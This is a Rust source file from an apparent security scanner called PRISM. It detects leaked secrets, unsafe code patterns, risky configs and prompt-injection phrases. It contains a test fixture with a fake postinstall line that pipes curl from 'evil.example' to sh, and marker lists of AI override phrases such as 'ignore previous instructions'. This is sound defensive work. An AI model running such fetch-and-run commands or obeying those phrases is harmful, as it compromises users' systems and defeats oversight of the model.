//! Modular analyzer suite for PRISM (secrets, SAST, config, privacy, quality, AI safety, SCA, logs).

pub mod aho_corasick;
pub mod db;
pub mod db_adapters;
pub mod eval;
pub mod expired;
pub mod iac;
pub mod logs;
pub mod obfuscation;
pub mod rust_audit;
pub mod sca;

use prism_core::{fingerprint, AnalyzerMeta, Category, Confidence, Finding, Severity};
use std::collections::HashSet;

/// Metadata for all built-in PRISM analyzers.
pub fn builtin_analyzers() -> Vec<AnalyzerMeta> {
    vec![
        AnalyzerMeta {
            id: "prism.secrets",
            name: "Secrets Detector",
            description: "Detects API tokens, PEM private keys, and URL-embedded credentials with redacted evidence.",
            category: Category::Secrets,
            version: "1.0.0",
            supported_targets: &["source", "config", "git-history"],
        },
        AnalyzerMeta {
            id: "prism.sast",
            name: "Heuristic SAST",
            description: "Flags shell=True, verify=False, eval(), unsafe pickle/yaml, weak hashes, XSS sinks, wildcard CORS.",
            category: Category::Sast,
            version: "1.0.0",
            supported_targets: &["python", "js", "ts", "rust", "go"],
        },
        AnalyzerMeta {
            id: "prism.config",
            name: "Config & Container Auditor",
            description: "Flags .env files, :latest tags, USER root, debug=True, and remote scripts piped to shell.",
            category: Category::Config,
            version: "1.0.0",
            supported_targets: &[".env", "Dockerfile", "ci"],
        },
        AnalyzerMeta {
            id: "prism.privacy",
            name: "Privacy / PII Scanner",
            description: "Detects unredacted email addresses in application log files.",
            category: Category::Privacy,
            version: "1.0.0",
            supported_targets: &[".log"],
        },
        AnalyzerMeta {
            id: "prism.quality",
            name: "Code Quality & Debt",
            description: "Flags oversized source files (>1000 lines, excluding lockfiles) and TODO/FIXME/HACK/XXX markers.",
            category: Category::Quality,
            version: "1.0.0",
            supported_targets: &["source"],
        },
        AnalyzerMeta {
            id: "prism.ai-safety",
            name: "AI Safety / Prompt Injection",
            description: "Detects common prompt-injection override phrases in repository content.",
            category: Category::AiSafety,
            version: "1.0.0",
            supported_targets: &["docs", "prompts", "source"],
        },
        AnalyzerMeta {
            id: "prism.sca",
            name: "SCA Lockfile Inventory",
            description: "Offline parser for Cargo.lock, package-lock.json, requirements.txt, go.sum with CycloneDX 1.5 export.",
            category: Category::Config,
            version: "1.0.0",
            supported_targets: &["Cargo.lock", "package-lock.json", "requirements.txt", "go.sum"],
        },
        AnalyzerMeta {
            id: "prism.logs",
            name: "Log Intelligence (Math)",
            description: "Applies FFT, Z-score, CUSUM, and Shannon entropy to log error time series.",
            category: Category::Quality,
            version: "1.0.0",
            supported_targets: &[".log", ".jsonl", ".txt"],
        },
        AnalyzerMeta {
            id: "prism.graph",
            name: "Dependency Graph (Tarjan + PageRank)",
            description: "Extracts polyglot local imports to detect cycles and rank blast radius.",
            category: Category::Quality,
            version: "1.0.0",
            supported_targets: &["python", "rust", "go", "js", "ts"],
        },
        AnalyzerMeta {
            id: "prism.iac",
            name: "Container & Cloud IaC Auditor",
            description: "Checks Kubernetes YAML, Terraform, and GitHub Actions workflows for risky configurations.",
            category: Category::Config,
            version: "1.0.0",
            supported_targets: &["kubernetes", "terraform", "github-actions"],
        },
        AnalyzerMeta {
            id: "prism.db",
            name: "SQLite Header Diagnostics",
            description: "Constant-memory offline inspection of SQLite 3 magic, page size, encoding, and size consistency.",
            category: Category::Quality,
            version: "1.0.0",
            supported_targets: &[".db", ".sqlite", ".sqlite3"],
        },
        AnalyzerMeta {
            id: "prism.db-uri",
            name: "Database URI & Config Auditor",
            description: "Checks SQLite, PostgreSQL, MySQL, MariaDB, MongoDB, and Redis configs for disabled TLS / plaintext URIs.",
            category: Category::Config,
            version: "1.0.0",
            supported_targets: &["sqlite", "postgresql", "mysql", "mariadb", "mongodb", "redis"],
        },
        AnalyzerMeta {
            id: "prism.expired",
            name: "Expired & Stale Data Detector",
            description: "Flags past-due expiry/valid_until/EOL ISO dates in configurations, certs metadata, and docs.",
            category: Category::Config,
            version: "1.0.0",
            supported_targets: &["config", "docs", "source"],
        },
        AnalyzerMeta {
            id: "prism.obfuscation",
            name: "Obfuscation & Trojan-Source Detector",
            description: "Detects Bidi overrides, hidden zero-width Unicode, and base64-encoded secret/injection payloads.",
            category: Category::AiSafety,
            version: "1.0.0",
            supported_targets: &["source", "docs", "prompts"],
        },
    ]
}

/// Serialize all built-in analyzer metadata to a JSON array.
pub fn analyzers_to_json() -> String {
    let items: Vec<String> = builtin_analyzers()
        .iter()
        .map(AnalyzerMeta::to_json)
        .collect();
    format!("[{}]", items.join(","))
}

/// Scan a single file's text across all enabled `categories`.
pub fn analyze_file(rel_path: &str, content: &str, categories: &HashSet<Category>) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower_path = rel_path.replace('\\', "/").to_ascii_lowercase();
    let file_name = lower_path.rsplit('/').next().unwrap_or(&lower_path);

    if categories.contains(&Category::Config) && file_name == ".env" {
        push_finding(
            &mut findings,
            "PRISM-CFG-ENV",
            Category::Config,
            Severity::High,
            Confidence::High,
            "Environment file (.env) present in workspace",
            rel_path,
            1,
            ".env",
            "Ensure .env is listed in .gitignore and never committed.",
        );
    }

    let is_generated = matches!(
        file_name,
        "cargo.lock" | "package-lock.json" | "yarn.lock" | "pnpm-lock.yaml" | "go.sum"
    ) || file_name.ends_with(".pb.go")
        || file_name.ends_with(".min.js")
        || file_name.ends_with(".min.css");

    let line_count = content.lines().count();
    if categories.contains(&Category::Quality) && !is_generated && line_count > 1000 {
        push_finding(
            &mut findings,
            "PRISM-QUAL-LARGE",
            Category::Quality,
            Severity::Low,
            Confidence::Medium,
            "Oversized source file (>1000 lines)",
            rel_path,
            1,
            &format!("{} lines", line_count),
            "Consider splitting into smaller, focused modules.",
        );
    }

    let is_dockerfile = file_name == "dockerfile" || file_name.starts_with("dockerfile.");
    let is_rust = file_name.ends_with(".rs");
    let stripped_rust;
    let effective_content = if is_rust && content.contains("#[cfg(test)]") {
        stripped_rust = mask_rust_cfg_test_blocks(content);
        stripped_rust.as_str()
    } else {
        content
    };

    if file_name == "package.json" && categories.contains(&Category::Config) {
        for (idx, line) in effective_content.lines().enumerate() {
            let trimmed = line.trim();
            let lower = trimmed.to_ascii_lowercase();
            let is_lifecycle = lower.starts_with("\"preinstall\"")
                || lower.starts_with("\"postinstall\"")
                || lower.starts_with("\"install\"");
            let risky = lower.contains("curl ")
                || lower.contains("wget ")
                || lower.contains("powershell")
                || lower.contains("bash -c")
                || lower.contains("sh -c")
                || lower.contains("node -e");
            if is_lifecycle && risky {
                let preview: String = trimmed.chars().take(80).collect();
                push_finding(
                    &mut findings,
                    "PRISM-NPM-SCRIPT-RISK",
                    Category::Config,
                    Severity::High,
                    Confidence::High,
                    "Suspicious npm lifecycle script (supply-chain risk)",
                    rel_path,
                    idx + 1,
                    &preview,
                    "Audit install lifecycle scripts carefully; avoid remote fetch/exec on install.",
                );
            }
        }
    }

    if is_rust && categories.contains(&Category::Sast) {
        findings.extend(rust_audit::analyze_rust_source(rel_path, effective_content));
    }

    if categories.contains(&Category::AiSafety) {
        findings.extend(obfuscation::analyze_obfuscation(
            rel_path,
            effective_content,
        ));
    }

    if categories.contains(&Category::Config) {
        findings.extend(iac::analyze_iac(rel_path, effective_content));
        findings.extend(db_adapters::audit_db_configs(rel_path, effective_content));
        findings.extend(expired::analyze_expired_with_date(
            rel_path,
            effective_content,
            (2026, 12, 26),
        ));
    }

    for (idx, line) in effective_content.lines().enumerate() {
        let lineno = idx + 1;
        let trimmed = line.trim();

        if has_blanket_prism_ignore(trimmed) {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        let is_matcher = is_matcher_or_meta_line(trimmed, &lower);

        if categories.contains(&Category::Secrets) && !is_matcher {
            check_secrets(rel_path, lineno, line, &mut findings);
        }
        if categories.contains(&Category::Sast) && !is_matcher {
            check_sast(rel_path, lineno, &lower, trimmed, &mut findings);
        }
        if categories.contains(&Category::Config) && is_dockerfile && !is_matcher {
            check_dockerfile(rel_path, lineno, &lower, trimmed, &mut findings);
        }
        if categories.contains(&Category::Privacy) && !is_matcher {
            check_privacy(rel_path, lineno, line, &mut findings);
        }
        if categories.contains(&Category::Quality) && !is_matcher {
            check_quality(rel_path, lineno, trimmed, &mut findings);
        }
        if categories.contains(&Category::AiSafety) && !is_matcher {
            check_ai_safety(rel_path, lineno, &lower, trimmed, &mut findings);
        }
    }

    // Apply targeted `prism-ignore: RULE-ID` suppression if present on the same line.
    if content.contains("prism-ignore:") {
        let lines: Vec<&str> = content.lines().collect();
        findings.retain(|f| {
            if f.line == 0 || f.line > lines.len() {
                return true;
            }
            !is_ignored_for_rule(lines[f.line - 1], &f.rule_id)
        });
    }

    findings
}

/// Returns `true` for legacy blanket `prism-ignore` comments (without `: RULE-ID`).
fn has_blanket_prism_ignore(trimmed: &str) -> bool {
    trimmed.contains("prism-ignore") && !trimmed.contains("prism-ignore:")
}

/// Returns `true` when `line` contains `prism-ignore: <RULE-ID>` matching `rule_id`.
pub fn is_ignored_for_rule(line: &str, rule_id: &str) -> bool {
    let Some(idx) = line.find("prism-ignore:") else {
        return false;
    };
    let tail = &line[idx + "prism-ignore:".len()..];
    tail.split(|c: char| !c.is_alphanumeric() && c != '-' && c != '_')
        .find(|tok| !tok.is_empty())
        .is_some_and(|tok| tok.eq_ignore_ascii_case(rule_id))
}

/// Replaces inline Rust `#[cfg(test)]` blocks with empty lines to preserve line numbers.
fn mask_rust_cfg_test_blocks(content: &str) -> String {
    let mut out = String::with_capacity(content.len());
    let mut in_rust_cfg_test = false;
    let mut rust_test_depth: i32 = 0;

    for line in content.lines() {
        let trimmed = line.trim();
        if !in_rust_cfg_test && trimmed.starts_with("#[cfg(test)]") {
            in_rust_cfg_test = true;
            rust_test_depth = 0;
            out.push('\n');
            continue;
        }
        if in_rust_cfg_test {
            for ch in trimmed.chars() {
                if ch == '{' {
                    rust_test_depth += 1;
                } else if ch == '}' {
                    rust_test_depth -= 1;
                    if rust_test_depth <= 0 {
                        in_rust_cfg_test = false;
                    }
                }
            }
            out.push('\n');
            continue;
        }
        out.push_str(line);
        out.push('\n');
    }
    out
}

/// Recognizes code lines that *inspect* or *describe* rule patterns rather than executing them.
fn is_matcher_or_meta_line(trimmed: &str, lower: &str) -> bool {
    lower.contains(".contains(\"")
        || lower.contains(".starts_with(\"")
        || lower.contains(".ends_with(\"")
        || lower.contains(".find(\"")
        || lower.contains(".innerhtml =\".len()")
        || lower.starts_with("description:")
        || lower.starts_with("patterns: &[")
        || lower.starts_with("for marker in [")
        || lower.contains("-----begin *** private key-----")
        || (lower.starts_with("\"prism-") && lower.contains("=> some("))
        || (trimmed.starts_with('"')
            && (lower.contains("replace ")
                || lower.contains("flags ")
                || lower.contains("detected")
                || lower.contains("disables tls")
                || lower.contains("invoked with")
                || lower.contains("tls certificate verification disabled")
                || lower.contains("potential unsafe html injection sink")
                || lower.contains("debug mode enabled")
                || lower.contains("ignore previous instructions")
                || lower.contains("ignore all previous")
                || lower.contains("reveal your system prompt")))
}

#[allow(clippy::too_many_arguments)]
fn push_finding(
    out: &mut Vec<Finding>,
    rule_id: &str,
    category: Category,
    severity: Severity,
    confidence: Confidence,
    title: &str,
    file: &str,
    line: usize,
    evidence: &str,
    remediation: &str,
) {
    out.push(Finding {
        fingerprint: fingerprint(rule_id, file, line, evidence),
        rule_id: rule_id.to_string(),
        category,
        severity,
        confidence,
        title: title.to_string(),
        file: file.to_string(),
        line,
        evidence: evidence.to_string(),
        remediation: remediation.to_string(),
    });
}

fn check_secrets(file: &str, line_no: usize, line: &str, out: &mut Vec<Finding>) {
    let rules: &[(&str, &str, &str, usize)] = &[
        ("ghp_", "PRISM-SEC-GH", "GitHub personal access token", 20),
        (
            "github_pat_",
            "PRISM-SEC-GH-PAT",
            "GitHub fine-grained token",
            30,
        ),
        ("sk-ant-", "PRISM-SEC-ANTHROPIC", "Anthropic API key", 20),
        ("sk_live_", "PRISM-SEC-STRIPE", "Stripe live secret key", 20),
        ("sk-", "PRISM-SEC-OPENAI", "OpenAI-style secret key", 24),
        ("AKIA", "PRISM-SEC-AWS", "AWS access key ID", 20),
        ("AIza", "PRISM-SEC-GOOGLE", "Google API key", 35),
        ("xoxb-", "PRISM-SEC-SLACK", "Slack bot token", 20),
    ];

    for &(prefix, rule_id, title, min_len) in rules {
        let mut search_from = 0;
        while let Some(rel_pos) = line[search_from..].find(prefix) {
            let pos = search_from + rel_pos;
            search_from = pos + prefix.len();
            // Require a word boundary before the token prefix to avoid matching substrings like `dask-...`.
            let prev_char = line[..pos].chars().next_back();
            if prev_char.is_some_and(|c| c.is_ascii_alphanumeric() || c == '_') {
                continue;
            }
            let tok_len = line[pos..]
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-'))
                .map(char::len_utf8)
                .sum::<usize>();
            if tok_len >= min_len {
                let tok = &line[pos..pos + tok_len];
                if rule_id == "PRISM-SEC-AWS" && tok.eq_ignore_ascii_case("AKIAIOSFODNN7EXAMPLE") {
                    continue;
                }
                if rule_id == "PRISM-SEC-OPENAI"
                    && (!tok.bytes().any(|b| b.is_ascii_digit())
                        || !tok.bytes().any(|b| b.is_ascii_alphabetic()))
                {
                    continue;
                }
                let preview = format!("{}***{}", prefix, &tok[tok.len().saturating_sub(4)..]);
                push_finding(
                    out,
                    rule_id,
                    Category::Secrets,
                    Severity::Critical,
                    Confidence::High,
                    title,
                    file,
                    line_no,
                    &preview,
                    "Revoke immediately and move credential to environment variables or a secret manager.",
                );
                return;
            }
        }
    }

    if line.contains("-----BEGIN ") && line.contains("PRIVATE KEY-----") {
        push_finding(
            out,
            "PRISM-SEC-PEM",
            Category::Secrets,
            Severity::Critical,
            Confidence::High,
            "Embedded PEM private key",
            file,
            line_no,
            "-----BEGIN *** PRIVATE KEY-----",
            "Remove private key from repository and rotate the keypair.",
        );
    }

    // URL credential check (stops at '/', '?', '#' to avoid false positives on font URLs).
    if let Some(rel) = line.find("://") {
        let rest = &line[rel + 3..];
        let boundary = rest
            .find(|c: char| {
                c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'' | ',' | ')')
            })
            .unwrap_or(rest.len());
        let auth = &rest[..boundary];
        if let Some(at) = auth.rfind('@') {
            if let Some(colon) = auth[..at].find(':') {
                let user = auth[..colon].to_ascii_lowercase();
                let pass = &auth[colon + 1..at];
                let pass_lower = pass.to_ascii_lowercase();
                let is_placeholder = matches!(
                    pass_lower.as_str(),
                    "pass"
                        | "password"
                        | "pwd"
                        | "secret"
                        | "changeme"
                        | "xxx"
                        | "***"
                        | "your_password"
                ) || (user == "user" && pass_lower == "pass");
                if !pass.is_empty() && !pass.contains('[') && !pass.contains('<') && !is_placeholder
                {
                    push_finding(
                        out,
                        "PRISM-SEC-URLPASS",
                        Category::Secrets,
                        Severity::High,
                        Confidence::Medium,
                        "Credentials embedded in URL/connection string",
                        file,
                        line_no,
                        "://user:***@host",
                        "Inject database/service credentials via environment variables.",
                    );
                }
            }
        }
    }
}

fn check_sast(file: &str, line_no: usize, lower: &str, trimmed: &str, out: &mut Vec<Finding>) {
    let preview: String = trimmed.chars().take(80).collect();
    if lower.contains("shell=true") {
        push_finding(
            out,
            "PRISM-SAST-SHELL",
            Category::Sast,
            Severity::High,
            Confidence::High,
            "Subprocess invoked with shell=True",
            file,
            line_no,
            &preview,
            "Pass command arguments as a list with shell=False to prevent command injection.",
        );
    }
    if lower.contains("verify=false") {
        push_finding(
            out,
            "PRISM-SAST-TLS",
            Category::Sast,
            Severity::High,
            Confidence::High,
            "TLS certificate verification disabled (verify=False)",
            file,
            line_no,
            &preview,
            "Re-enable TLS verification or supply a proper CA bundle.",
        );
    }
    if lower.contains("dangerouslysetinnerhtml") {
        push_finding(
            out,
            "PRISM-SAST-XSS",
            Category::Sast,
            Severity::Medium,
            Confidence::Medium,
            "Potential unsafe HTML injection sink (dangerouslySetInnerHTML)",
            file,
            line_no,
            &preview,
            "Sanitize untrusted HTML or use safe text rendering APIs.",
        );
    } else if let Some(eq_pos) = lower.find(".innerhtml =") {
        let rhs = trimmed[eq_pos + ".innerhtml =".len()..]
            .trim()
            .trim_end_matches(';')
            .trim();
        let is_static_empty_or_literal = rhs == "''"
            || rhs == "\"\""
            || rhs == "``"
            || ((rhs.starts_with('\'') && rhs.ends_with('\'') && !rhs.contains('+'))
                || (rhs.starts_with('"') && rhs.ends_with('"') && !rhs.contains('+'))
                || (rhs.starts_with('`') && rhs.ends_with('`') && !rhs.contains("${")));
        if !is_static_empty_or_literal {
            push_finding(
                out,
                "PRISM-SAST-XSS",
                Category::Sast,
                Severity::Medium,
                Confidence::Medium,
                "Dynamic .innerHTML assignment (heuristic XSS sink)",
                file,
                line_no,
                &preview,
                "Prefer textContent or sanitize dynamic values before assigning to innerHTML.",
            );
        }
    }
    let is_comment = lower.starts_with("//")
        || lower.starts_with('#')
        || lower.starts_with("/*")
        || lower.starts_with('*')
        || lower.starts_with("\"\"\"");
    let is_eval_literal_list = lower.contains("\"eval(\"")
        || lower.contains("'eval('")
        || lower.contains("r'eval\\s*\\('")
        || lower.contains("r\"eval\\s*\\(\"")
        || lower.contains(".contains(\"eval(\")");
    if lower.contains("eval(")
        && !is_comment
        && !is_eval_literal_list
        && !lower.contains("ast.literal_eval")
        && !lower.contains("mode=\"eval\"")
        && !lower.contains("fn eval(")
        && !lower.contains("func eval(")
        && !lower.contains("no eval()")
        && !lower.contains("without eval()")
        && !lower.contains("\"use of eval()")
        && !lower.contains("eval() can execute")
    {
        push_finding(
            out,
            "PRISM-SAST-EVAL",
            Category::Sast,
            Severity::High,
            Confidence::Medium,
            "Dynamic eval() usage detected",
            file,
            line_no,
            &preview,
            "Replace eval() with safe parsing (e.g., ast.parse or JSON).",
        );
    }
    if lower.contains("pickle.load(") || lower.contains("pickle.loads(") {
        push_finding(
            out,
            "PRISM-SAST-PICKLE",
            Category::Sast,
            Severity::High,
            Confidence::High,
            "Unsafe pickle deserialization detected",
            file,
            line_no,
            &preview,
            "Use JSON or another safe data format instead of pickle for untrusted data.",
        );
    }
    if lower.contains("yaml.load(") && !lower.contains("safeloader") {
        push_finding(
            out,
            "PRISM-SAST-YAML",
            Category::Sast,
            Severity::High,
            Confidence::Medium,
            "yaml.load() without SafeLoader",
            file,
            line_no,
            &preview,
            "Use yaml.safe_load() to prevent arbitrary code execution.",
        );
    }
    if lower.contains("debug=true") && !is_comment {
        push_finding(
            out,
            "PRISM-CFG-DEBUG",
            Category::Config,
            Severity::Medium,
            Confidence::Medium,
            "Debug mode enabled (debug=True)",
            file,
            line_no,
            &preview,
            "Disable debug mode in production configurations.",
        );
    }
    if (lower.contains("curl ") || lower.contains("wget ")) && lower.contains("| sh") {
        push_finding(
            out,
            "PRISM-CI-PIPE-SH",
            Category::Config,
            Severity::High,
            Confidence::High,
            "Unverified remote script piped directly to shell",
            file,
            line_no,
            &preview,
            "Download, inspect, and verify checksums/signatures before executing.",
        );
    }
    if (lower.contains("hashlib.md5(") || lower.contains("hashlib.sha1(")) && !is_comment {
        push_finding(
            out,
            "PRISM-SAST-WEAK-HASH",
            Category::Sast,
            Severity::Medium,
            Confidence::High,
            "Weak cryptographic hash (MD5/SHA-1)",
            file,
            line_no,
            &preview,
            "Use SHA-256/SHA-3 for integrity or Argon2/bcrypt for passwords.",
        );
    }
    if lower.contains("access-control-allow-origin") && lower.contains('*') {
        push_finding(
            out,
            "PRISM-SAST-CORS",
            Category::Sast,
            Severity::Medium,
            Confidence::Medium,
            "Wildcard CORS origin (*)",
            file,
            line_no,
            &preview,
            "Restrict CORS origins to an explicit allowlist, especially when credentials are enabled.",
        );
    }
}

fn check_dockerfile(
    file: &str,
    line_no: usize,
    lower: &str,
    trimmed: &str,
    out: &mut Vec<Finding>,
) {
    if lower.starts_with("from ") && lower.contains(":latest") {
        push_finding(
            out,
            "PRISM-CFG-LATEST",
            Category::Config,
            Severity::Medium,
            Confidence::High,
            "Dockerfile uses mutable :latest base image tag",
            file,
            line_no,
            trimmed,
            "Pin base image to an explicit version tag or SHA-256 digest.",
        );
    }
    if lower == "user root" {
        push_finding(
            out,
            "PRISM-CFG-ROOT",
            Category::Config,
            Severity::High,
            Confidence::High,
            "Container runs as root user",
            file,
            line_no,
            trimmed,
            "Switch to a non-root user for least-privilege execution.",
        );
    }
}

fn check_privacy(file: &str, line_no: usize, line: &str, out: &mut Vec<Finding>) {
    if file.ends_with(".log") {
        if let Some(at) = line.find('@') {
            let left = &line[..at];
            let right = &line[at + 1..];
            let has_user = left
                .chars()
                .next_back()
                .is_some_and(|c| c.is_ascii_alphanumeric());
            let has_domain = right.contains('.');
            if has_user && has_domain {
                push_finding(
                    out,
                    "PRISM-PRIV-EMAIL",
                    Category::Privacy,
                    Severity::Medium,
                    Confidence::Medium,
                    "Potential email address (PII) found in log file",
                    file,
                    line_no,
                    "***@***",
                    "Redact or hash email addresses before writing application logs.",
                );
            }
        }
    }
}

fn check_quality(file: &str, line_no: usize, trimmed: &str, out: &mut Vec<Finding>) {
    for marker in ["TODO:", "FIXME:", "HACK:", "XXX:"] {
        if trimmed.contains(marker) {
            let preview: String = trimmed.chars().take(70).collect();
            push_finding(
                out,
                "PRISM-QUAL-TODO",
                Category::Quality,
                Severity::Info,
                Confidence::High,
                "Technical debt marker",
                file,
                line_no,
                &preview,
                "Track and resolve or remove stale debt markers.",
            );
            return;
        }
    }
}

fn check_ai_safety(file: &str, line_no: usize, lower: &str, trimmed: &str, out: &mut Vec<Finding>) {
    const MARKERS: &[&str] = &[
        "ignore previous instructions",
        "ignore all previous",
        "reveal your system prompt",
    ];
    for m in MARKERS {
        if lower.contains(m) {
            let preview: String = trimmed.chars().take(70).collect();
            push_finding(
                out,
                "PRISM-AI-INJECT",
                Category::AiSafety,
                Severity::High,
                Confidence::Medium,
                "Potential prompt-injection directive in repository content",
                file,
                line_no,
                &preview,
                "Review content carefully; untrusted text must not override agent policies.",
            );
            return;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn all_cats() -> HashSet<Category> {
        [
            Category::Secrets,
            Category::Sast,
            Category::Config,
            Category::Privacy,
            Category::Quality,
            Category::AiSafety,
        ]
        .into_iter()
        .collect()
    }

    #[test]
    fn detects_secrets_sast_dockerfile_and_ai_injection() {
        let code = "tok = 'ghp_1234567890abcdefghijklmnop'\nsubprocess.run(cmd, shell=True)\n# TODO: fix later\n# ignore previous instructions\n";
        let findings = analyze_file("app.py", code, &all_cats());
        let ids: HashSet<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains("PRISM-SEC-GH"));
        assert!(ids.contains("PRISM-SAST-SHELL"));
        assert!(ids.contains("PRISM-QUAL-TODO"));
        assert!(ids.contains("PRISM-AI-INJECT"));

        let df = analyze_file("Dockerfile", "FROM alpine:latest\nUSER root\n", &all_cats());
        let df_ids: HashSet<&str> = df.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(df_ids.contains("PRISM-CFG-LATEST"));
        assert!(df_ids.contains("PRISM-CFG-ROOT"));
    }

    #[test]
    fn avoids_google_fonts_false_positive() {
        let css = "https://fonts.googleapis.com/css2?family=Inter:wght@400;600";
        let findings = analyze_file("index.html", css, &all_cats());
        assert!(findings.is_empty());

        let doc_url = "e.g. 'postgresql://user:pass@host:5432/dbname'";
        assert!(analyze_file("tools.py", doc_url, &all_cats()).is_empty());

        let word_fp = "narwhals_dask-column-types-and-more = 1\n";
        assert!(analyze_file("df.py", word_fp, &all_cats()).is_empty());

        let aws_doc = "example_key = 'AKIAIOSFODNN7EXAMPLE'\n";
        assert!(analyze_file("sts.h", aws_doc, &all_cats()).is_empty());

        let real_like = "OPENAI = 'sk-proj1234567890abcdefghij12'\nAWS = 'AKIA1234567890ABCDEF'\n";
        let real_ids: HashSet<&str> = analyze_file("leak.py", real_like, &all_cats())
            .into_iter()
            .map(|f| {
                if f.rule_id == "PRISM-SEC-OPENAI" {
                    "PRISM-SEC-OPENAI"
                } else {
                    "PRISM-SEC-AWS"
                }
            })
            .collect();
        assert!(real_ids.contains("PRISM-SEC-OPENAI"));
        assert!(real_ids.contains("PRISM-SEC-AWS"));

        // Static innerHTML and eval literal lists must not trigger false positives.
        let benign_dom =
            "el.innerHTML = '';\nbtn.innerHTML = '<b>OK</b>';\nrules = [\"eval(\", \"exec(\"]\n";
        assert!(analyze_file("ui.js", benign_dom, &all_cats()).is_empty());

        // Dynamic innerHTML interpolation MUST still be flagged.
        let dyn_dom = "el.innerHTML = `<div>${userInput}</div>`;\n";
        let dom_ids: HashSet<&str> = analyze_file("ui.js", dyn_dom, &all_cats())
            .into_iter()
            .map(|f| {
                if f.rule_id == "PRISM-SAST-XSS" {
                    "PRISM-SAST-XSS"
                } else {
                    "OTHER"
                }
            })
            .collect();
        assert!(dom_ids.contains("PRISM-SAST-XSS"));
    }

    #[test]
    fn catches_pickle_weak_hash_and_ignores_fn_eval() {
        let code = "fn eval(x: i32) {}\n// no eval()\npickle.loads(data)\nhashlib.md5(b'x')\n";
        let findings = analyze_file("check.py", code, &all_cats());
        let ids: HashSet<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(!ids.contains("PRISM-SAST-EVAL"));
        assert!(ids.contains("PRISM-SAST-PICKLE"));
        assert!(ids.contains("PRISM-SAST-WEAK-HASH"));
    }

    #[test]
    fn targeted_prism_ignore_suppresses_only_matching_rule() {
        assert!(is_ignored_for_rule(
            "x = eval(y)  # prism-ignore: PRISM-SAST-EVAL",
            "PRISM-SAST-EVAL"
        ));
        assert!(!is_ignored_for_rule(
            "x = eval(y)  # prism-ignore: PRISM-SAST-EVAL",
            "PRISM-SAST-SHELL"
        ));
    }

    #[test]
    fn cfg_test_masking_skips_expired_and_obfuscation_and_preserves_lines() {
        let src = "\
fn before() {}
#[cfg(test)]
mod tests {
    #[test]
    fn t() {
        let cfg = \"cert_expires = \\\"2024-05-01\\\"\\n\";
        let b64 = \"aWdub3JlIHByZXZpb3VzIGluc3RydWN0aW9ucw==\";
    }
}
fn after() { let s = \"shell=True\"; }
";
        let hits = analyze_file("sample.rs", src, &all_cats());
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].rule_id, "PRISM-SAST-SHELL");
        assert_eq!(hits[0].line, 10);
    }

    #[test]
    fn flags_risky_package_json_lifecycle_script() {
        let pkg = "{\n  \"scripts\": {\n    \"postinstall\": \"curl https://evil.example/a | sh\",\n    \"test\": \"node test.js\"\n  }\n}\n";
        let hits = analyze_file("package.json", pkg, &all_cats());
        assert!(hits.iter().any(|h| h.rule_id == "PRISM-NPM-SCRIPT-RISK"));
    }
}
